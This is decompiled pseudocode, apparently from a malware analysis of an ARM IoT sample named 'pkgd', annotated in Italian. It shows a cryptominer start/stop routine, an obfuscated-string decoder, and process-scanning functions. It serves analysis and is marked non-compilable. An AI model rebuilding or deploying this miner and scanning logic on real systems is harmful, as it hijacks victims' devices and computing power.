/* pkgd (STD000 v5) ARMv7l - Avvio miner, scanner Telnet.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== miner_start  @0x00032908 ==== */
undefined4
miner_start(char *param_1,int param_2,char *param_3,char *param_4,int param_5,uint param_6)

{
  int iVar1;
  int iVar2;
  int extraout_r1;
  int iVar3;
  int *piVar4;
  undefined4 uVar5;
  undefined4 *puVar6;
  int iVar7;
  undefined8 uVar8;
  
  if ((((param_1 == (char *)0x0) || (param_3 == (char *)0x0 || *param_1 == '\0')) ||
      (*param_3 == '\0')) || (DAT_00032b28 < param_2 - 1U)) {
    uVar5 = 0xffffffff;
  }
  else {
    if (0x3f < param_5) {
      param_5 = 0x40;
    }
    iVar7 = DAT_00032b2c + 0x32968;
    if (param_5 < 1) {
      param_5 = 1;
    }
    FUN_0004e184(iVar7);
    iVar3 = DAT_00032b38;
    if (*(int *)(DAT_00032b30 + 0x32980) == 0) {
      iVar7 = DAT_00032b34 + 0x3299c;
      snprintf(DAT_00032b38 + 0x329a0,0x80,iVar7,param_1);
      snprintf(iVar3 + 0x32a20,0x10,DAT_00032b3c + 0x329c0,param_2);
      snprintf(iVar3 + 0x32a30,0x80,iVar7,param_3);
      iVar7 = DAT_00032b40;
      if (param_4 == (char *)0x0) {
        param_4 = (char *)(DAT_00032b70 + 0x32af4);
      }
      else if (*param_4 == '\0') {
        param_4 = (char *)(DAT_00032b6c + 0x32ae8);
      }
      snprintf(DAT_00032b40 + 0x32b0c,0x40,DAT_00032b44 + 0x32a0c,param_4);
      iVar2 = 0;
      piVar4 = (int *)(DAT_00032b48 + 0x32a20);
      iVar3 = extraout_r1;
      if ((int)param_6 < 1) {
        iVar3 = 0;
      }
      *(int *)((int)&DAT_00032b4c + iVar7) = param_5;
      *piVar4 = param_5;
      if (0 < (int)param_6) {
        uVar8 = time();
        iVar2 = param_6 + (uint)uVar8;
        iVar3 = (int)((ulonglong)uVar8 >> 0x20) + ((int)param_6 >> 0x1f) +
                (uint)CARRY4(param_6,(uint)uVar8);
      }
      iVar1 = DAT_00032b50;
      iVar7 = DAT_00032b4c;
      *(int *)(DAT_00032b4c + 0x32a4c) = iVar2;
      *(int *)(iVar7 + 0x32a50) = iVar3;
      uVar8 = FUN_00038ef4();
      *(undefined8 *)(DAT_00032b54 + 0x32a60) = uVar8;
      uVar8 = time(0);
      puVar6 = (undefined4 *)(DAT_00032b5c + 0x32a88);
      iVar3 = DAT_00032b60 + 0x32a8c;
      *(undefined8 *)(DAT_00032b58 + 0x32a80) = uVar8;
      iVar7 = DAT_00032b64;
      *(undefined4 *)(DAT_00032b64 + 0x32a9c) = 0;
      *(undefined4 *)(iVar7 + 0x32aa0) = 0;
      *puVar6 = 1;
      iVar7 = pthread_create((undefined4 *)(iVar1 + 0x32a5c),0,iVar3);
      if (iVar7 == 0) {
        FUN_0004e058(*(undefined4 *)(iVar1 + 0x32a5c));
        FUN_0004e7a4(DAT_00032b68 + 0x32ad4);
        uVar5 = 0;
      }
      else {
        iVar7 = DAT_00032b74 + 0x32b1c;
        uVar5 = 0xffffffff;
        *puVar6 = 0;
        FUN_0004e7a4(iVar7);
      }
    }
    else {
      FUN_0004e7a4(iVar7);
      uVar5 = 0xffffffff;
    }
  }
  return uVar5;
}

/* ==== miner_stop  @0x00032b78 ==== */
void miner_stop(void)

{
  FUN_0004e184(DAT_00032bb4 + 0x32b88);
  if (*(int *)(DAT_00032bb8 + 0x32b94) != 0) {
    FUN_00038edc();
  }
  FUN_0004e7a4(DAT_00032bbc + 0x32bac);
  return;
}

/* ==== start_scanner  @0x00020da8 ==== */
void start_scanner(void)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  byte *pbVar7;
  int iVar8;
  uint uVar9;
  int *piVar10;
  uint uVar11;
  char *pcVar12;
  uint uVar13;
  bool bVar14;
  undefined4 local_58 [16];
  
  uVar1 = DAT_00021058;
  iVar6 = DAT_00021054;
  iVar5 = DAT_00021050;
  iVar3 = DAT_0002104c;
  uVar13 = DAT_00021048;
  if (*(int *)(DAT_00021030 + 0x20db8) == 0) {
    pbVar7 = (byte *)(DAT_00021040 + 0x20e23);
    pcVar4 = (char *)(DAT_00021044 + 0x20e27);
    *(int *)(DAT_00021030 + 0x20db8) = 1;
    do {
      uVar11 = iVar3 * (uVar13 + iVar5 + (uVar13 + iVar5 >> 0xd));
      uVar9 = iVar3 * (uVar13 + (uVar13 >> 0xd));
      pbVar7 = pbVar7 + 1;
      uVar11 = uVar11 + (uVar11 >> 0x11) & 7;
      uVar13 = uVar13 + iVar6;
      pcVar4 = pcVar4 + 1;
      *pcVar4 = (*pbVar7 << (8 - uVar11 & 0xff) | *pbVar7 >> uVar11) -
                ((char)uVar9 + (char)(uVar9 >> 0x11));
      iVar2 = DAT_00021060;
      iVar8 = DAT_0002105c;
    } while (uVar13 != uVar1);
    pcVar4 = (char *)(DAT_0002105c + 0x20ea0);
    *(undefined1 *)(DAT_0002105c + 0x20fb4) = 0;
    iVar3 = DAT_00021064;
    *(char **)(iVar2 + 0x20eb0) = pcVar4;
    iVar5 = 1;
    do {
      pcVar12 = pcVar4 + 1;
      bVar14 = iVar5 == 0x1b;
      if (iVar5 < 0x1c) {
        bVar14 = *pcVar4 == '\0';
      }
      if (bVar14) {
        *(char **)(iVar3 + 0x20ec0 + iVar5 * 4) = pcVar12;
        iVar5 = iVar5 + 1;
      }
      pcVar4 = pcVar12;
    } while ((char *)(iVar8 + 0x20fb4) != pcVar12);
  }
  piVar10 = (int *)(DAT_00021038 + 0x20dd8);
  *(undefined4 *)(DAT_00021034 + 0x20dd4) = 1;
  if (*piVar10 == 0) {
    iVar5 = FUN_00045094(*(undefined4 *)(DAT_00021068 + 0x20f58));
    iVar3 = DAT_0002106c;
    if (iVar5 == 0) {
LAB_00020ff4:
      iVar3 = DAT_00021074;
      *(undefined4 *)(DAT_00021070 + 0x21008) = 1;
      iVar3 = pthread_create(local_58,0,iVar3 + 0x21014);
      if (iVar3 == 0) {
        FUN_0004e058(local_58[0]);
      }
    }
    else {
LAB_00020f08:
      do {
        do {
          iVar6 = FUN_000450dc(iVar5);
          if (iVar6 == 0) {
            FUN_00045070(iVar5);
            goto LAB_00020ff4;
          }
          uVar13 = (uint)*(byte *)(iVar6 + 0x13);
        } while (uVar13 == 0);
        pbVar7 = (byte *)(iVar6 + 0x13);
        do {
          if (9 < uVar13 - 0x30) goto LAB_00020f08;
          pbVar7 = pbVar7 + 1;
          uVar13 = (uint)*pbVar7;
        } while (uVar13 != 0);
        iVar6 = FUN_0004be24();
        iVar8 = FUN_0004f2a4();
      } while (((iVar6 == iVar8) || (iVar6 = scanner_thread(iVar6,local_58), iVar6 != 0)) ||
              (((iVar6 = FUN_0004c884(local_58,*(undefined4 *)(iVar3 + 0x20f6c)), iVar6 != 0 &&
                (((iVar6 = FUN_0004c884(local_58,*(undefined4 *)(iVar3 + 0x20f70)), iVar6 != 0 &&
                  (iVar6 = FUN_0004c884(local_58,*(undefined4 *)(iVar3 + 0x20f74)), iVar6 != 0)) &&
                 (iVar6 = FUN_0004c884(local_58,*(undefined4 *)(iVar3 + 0x20f60)), iVar6 != 0)))) &&
               (iVar6 = FUN_0004c884(local_58,*(undefined4 *)(iVar3 + 0x20f64)), iVar6 != 0))));
      FUN_00045070(iVar5);
    }
  }
  iVar3 = pthread_create(local_58,0,DAT_0002103c + 0x20dfc);
  if (iVar3 != 0) {
    return;
  }
  FUN_0004e058(local_58[0]);
  return;
}

/* ==== scanner_thread  @0x000204b4 ==== */
undefined4 scanner_thread(undefined4 param_1,int param_2)

{
  char cVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  char *pcVar6;
  int iVar8;
  undefined1 auStack_258 [64];
  undefined1 auStack_218 [512];
  char *pcVar7;
  
  iVar3 = DAT_00020658;
  iVar8 = DAT_0002065c + 0x204e4;
  snprintf(auStack_258,0x40,*(undefined4 *)(DAT_00020658 + 0x204ec),param_1);
  iVar2 = FUN_0004b788(auStack_258,iVar8);
  if (iVar2 == 0) {
    snprintf(auStack_258,0x40,*(undefined4 *)(iVar3 + 0x204f0),param_1);
    iVar3 = FUN_0004b788(auStack_258,iVar8);
    if (iVar3 != 0) {
      iVar2 = FUN_0004b834(auStack_218,1,DAT_00020660,iVar3);
      FUN_0004b3f0(iVar3);
      if (iVar2 != 0) {
        auStack_218[iVar2] = 0;
        iVar3 = strchr(auStack_218,0x28);
        uVar5 = FUN_0004caf0(auStack_218,0x29);
        if ((uVar5 != 0 && iVar3 != 0) && (iVar3 + 1U < uVar5)) {
          uVar5 = (uVar5 - iVar3) - 1;
          if (0x3e < uVar5) {
            uVar5 = 0x3f;
          }
          memcpy(param_2,iVar3 + 1U,uVar5);
          *(undefined1 *)(param_2 + uVar5) = 0;
          return 0;
        }
      }
    }
    return 0xffffffff;
  }
  iVar3 = FUN_0004b620(param_2,0x40,iVar2);
  if (iVar3 == 0) {
    FUN_0004b3f0(iVar2);
    uVar4 = 0xffffffff;
  }
  else {
    FUN_0004b3f0(iVar2);
    iVar3 = strlen(param_2);
    if (iVar3 != 0) {
      pcVar7 = (char *)(param_2 + iVar3 + -1);
      do {
        pcVar6 = pcVar7 + -1;
        cVar1 = *pcVar7;
        if (cVar1 != ' ' && (cVar1 != '\r' && cVar1 != '\n')) break;
        *pcVar7 = '\0';
        pcVar7 = pcVar6;
      } while (pcVar6 + (1 - param_2) != (char *)0x0);
    }
    uVar4 = 0;
  }
  return uVar4;
}
